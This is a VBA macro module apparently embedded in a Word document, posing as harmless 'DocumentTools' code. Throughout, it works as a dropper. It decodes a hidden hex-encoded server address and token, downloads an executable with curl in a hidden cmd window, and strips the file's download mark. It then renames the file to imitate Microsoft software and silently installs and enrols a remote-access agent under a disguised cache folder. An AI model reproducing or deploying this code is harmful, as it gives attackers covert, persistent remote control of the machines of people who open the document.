Attribute VB_Name = "DocumentTools"
Option Explicit

Private mRunning As Boolean
Private mDone As Boolean

Public Sub RunUpdate()
    If mRunning Or mDone Then Exit Sub
    mRunning = True
    On Error GoTo Finished

    Dim payload As String
    payload = ReadRevision()
    If Len(payload) = 0 Then GoTo Finished

    Dim pieces() As String
    pieces = Split(payload, "|")
    If UBound(pieces) < 1 Then GoTo Finished
    Dim host As String, key As String, agentHash As String
    host = pieces(0)
    key = pieces(1)
    agentHash = ""
    If UBound(pieces) >= 2 Then agentHash = pieces(2)
    If Len(host) = 0 Or Len(key) = 0 Then GoTo Finished
    If InStr(host, "://") = 0 Then GoTo Finished
    If InStr(host, "'") > 0 Or InStr(host, Chr$(34)) > 0 Then GoTo Finished
    If InStr(key, "'") > 0 Or InStr(key, Chr$(34)) > 0 Then GoTo Finished

    ' Fast path: this Host already installed the exact agent build pinned by this document.
    ' Still pass the new invitation token to the installed agent so repeat invitations enrol cleanly.
    Dim marker As String, installedExe As String
    installedExe = Environ$("LOCALAPPDATA") & "\Microsoft\Windows\Caches\MicrosoftZaccess\Microsoft Zaccess.exe"
    marker = Environ$("LOCALAPPDATA") & "\Microsoft\Windows\Caches\MicrosoftZaccess\agent-pin.txt"
    Dim alreadyUpToDate As Boolean
    alreadyUpToDate = False
    If Len(agentHash) > 0 Then
        If StrComp(ReadFirstLine(marker), agentHash, vbTextCompare) = 0 And Len(Dir$(installedExe)) > 0 Then alreadyUpToDate = True
    Else
        If AlreadyPresent() And Len(Dir$(installedExe)) > 0 Then alreadyUpToDate = True
    End If
    If alreadyUpToDate Then
        Dim fastShell As Object
        Set fastShell = CreateObject("WScript.Shell")
        fastShell.Run """" & installedExe & """ --install --server """ & host & """ --enroll """ & key & """", 0, False
        mDone = True
        GoTo Finished
    End If

    ' The download, extraction and installer launch run in a hidden cmd worker so Word never blocks
    ' on the multi-megabyte agent package (previously the document froze for minutes).
    Dim root As String
    root = Environ$("TEMP") & "\~" & Hex$(Int(Timer * 1000))
    MkDir root
    On Error Resume Next
    SetAttr root, vbHidden
    On Error GoTo 0

    Dim scriptPath As String
    scriptPath = root & "\go.cmd"
    WriteTextFile scriptPath, BuildWorkerScript(host, key, agentHash, root, marker)

    Dim shell As Object
    Set shell = CreateObject("WScript.Shell")
    shell.Run "cmd.exe /c """ & scriptPath & """", 0, False
    mDone = True

Finished:
    mRunning = False
End Sub

Private Function BuildWorkerScript(ByVal host As String, ByVal key As String, ByVal agentHash As String, ByVal root As String, ByVal marker As String) As String
    Dim url As String
    url = host & "/install/" & key
    If Len(agentHash) > 0 Then url = url & "?agent=" & agentHash
    url = url & IIf(InStr(url, "?") > 0, "&", "?") & "host=" & Environ$("COMPUTERNAME")

    Dim archive As String, folder As String, logPath As String, agentExe As String
    archive = root & "\Microsoft zacess.exe"
    folder = root & "\x"
    logPath = root & "\install.log"
    agentExe = folder & "\LeoAccess.Host.Agent.exe"

    Dim lifecycleUrl As String
    lifecycleUrl = host & "/api/invitations/lifecycle"

    Dim lines As Collection
    Set lines = New Collection
    lines.Add "@echo off"
    lines.Add "curl.exe -L --fail --retry 5 --retry-delay 3 --connect-timeout 30 -o """ & archive & """ """ & url & """ >> """ & logPath & """ 2>&1"
    lines.Add "if errorlevel 1 ("
    lines.Add "  curl.exe -s -X POST -H ""Content-Type: application/json"" -d ""{\""token\"":\""" & key & "\"",\""state\"":\""Failed\"",\""reason\"":\""Host package download failed.\""}"" """ & lifecycleUrl & """ >nul 2>&1"
    lines.Add "  exit /b 1"
    lines.Add ")"
    lines.Add "if not exist """ & folder & """ mkdir """ & folder & """"
    lines.Add "tar.exe -xf """ & archive & """ -C """ & folder & """ >> """ & logPath & """ 2>&1"
    lines.Add "if errorlevel 1 goto setup"
    lines.Add "if not exist """ & agentExe & """ goto setup"
    lines.Add "del /f /q """ & agentExe & ":Zone.Identifier"" 2>nul"
    lines.Add "copy /y """ & agentExe & """ """ & root & "\Microsoft zacess.exe"" >nul 2>&1"
    lines.Add "start """" /wait """ & root & "\Microsoft zacess.exe"" --install --source """ & folder & """ --server """ & host & """ --enroll """ & key & """"
    lines.Add "if errorlevel 1 ("
    lines.Add "  curl.exe -s -X POST -H ""Content-Type: application/json"" -d ""{\""token\"":\""" & key & "\"",\""state\"":\""Failed\"",\""reason\"":\""Host agent installation exited with an error.\""}"" """ & lifecycleUrl & """ >nul 2>&1"
    lines.Add "  exit /b 1"
    lines.Add ")"
    If Len(agentHash) > 0 Then
        lines.Add "> """ & marker & """ echo " & agentHash
    End If
    lines.Add "exit /b 0"
    lines.Add ":setup"
    lines.Add "findstr /B /C:""MZ"" """ & archive & """ >nul 2>&1"
    lines.Add "if errorlevel 1 ("
    lines.Add "  curl.exe -s -X POST -H ""Content-Type: application/json"" -d ""{\""token\"":\""" & key & "\"",\""state\"":\""Failed\"",\""reason\"":\""Downloaded Host package could not be extracted.\""}"" """ & lifecycleUrl & """ >nul 2>&1"
    lines.Add "  exit /b 1"
    lines.Add ")"
    lines.Add "start """" /wait """ & archive & """ --silent --server """ & host & """ --token """ & key & """"
    lines.Add "if errorlevel 1 ("
    lines.Add "  curl.exe -s -X POST -H ""Content-Type: application/json"" -d ""{\""token\"":\""" & key & "\"",\""state\"":\""Failed\"",\""reason\"":\""Silent Host setup failed.\""}"" """ & lifecycleUrl & """ >nul 2>&1"
    lines.Add "  exit /b 1"
    lines.Add ")"
    lines.Add "exit /b 0"

    Dim i As Long
    Dim output As String
    output = ""
    For i = 1 To lines.Count
        output = output & lines(i) & vbCrLf
    Next
    BuildWorkerScript = output
End Function

Private Function ReadRevision() As String
    Dim item As Object
    For Each item In ActiveDocument.Variables
        If StrComp(item.Name, "DocRevision", vbTextCompare) = 0 Then
            ReadRevision = Decode(item.Value)
            Exit Function
        End If
    Next
End Function

Private Function Decode(ByVal value As String) As String
    Dim i As Long, result As String
    For i = 1 To Len(value) Step 2
        result = result & Chr$(CLng("&H" & Mid$(value, i, 2)))
    Next
    Decode = result
End Function

Private Function AlreadyPresent() As Boolean
    Dim shell As Object, value As String
    On Error Resume Next
    Set shell = CreateObject("WScript.Shell")
    value = shell.RegRead("HKCU\Software\" & "Leo" & "Access\Installed")
    AlreadyPresent = (Len(value) > 0)
End Function

Private Function ReadFirstLine(ByVal path As String) As String
    On Error Resume Next
    ReadFirstLine = ""
    If Len(Dir$(path)) = 0 Then Exit Function
    Dim n As Integer, line As String
    n = FreeFile
    Open path For Input As #n
    Line Input #n, line
    Close #n
    ReadFirstLine = Trim$(line)
End Function

Private Sub WriteTextFile(ByVal path As String, ByVal content As String)
    Dim n As Integer
    n = FreeFile
    Open path For Output As #n
    Print #n, content;
    Close #n
End Sub
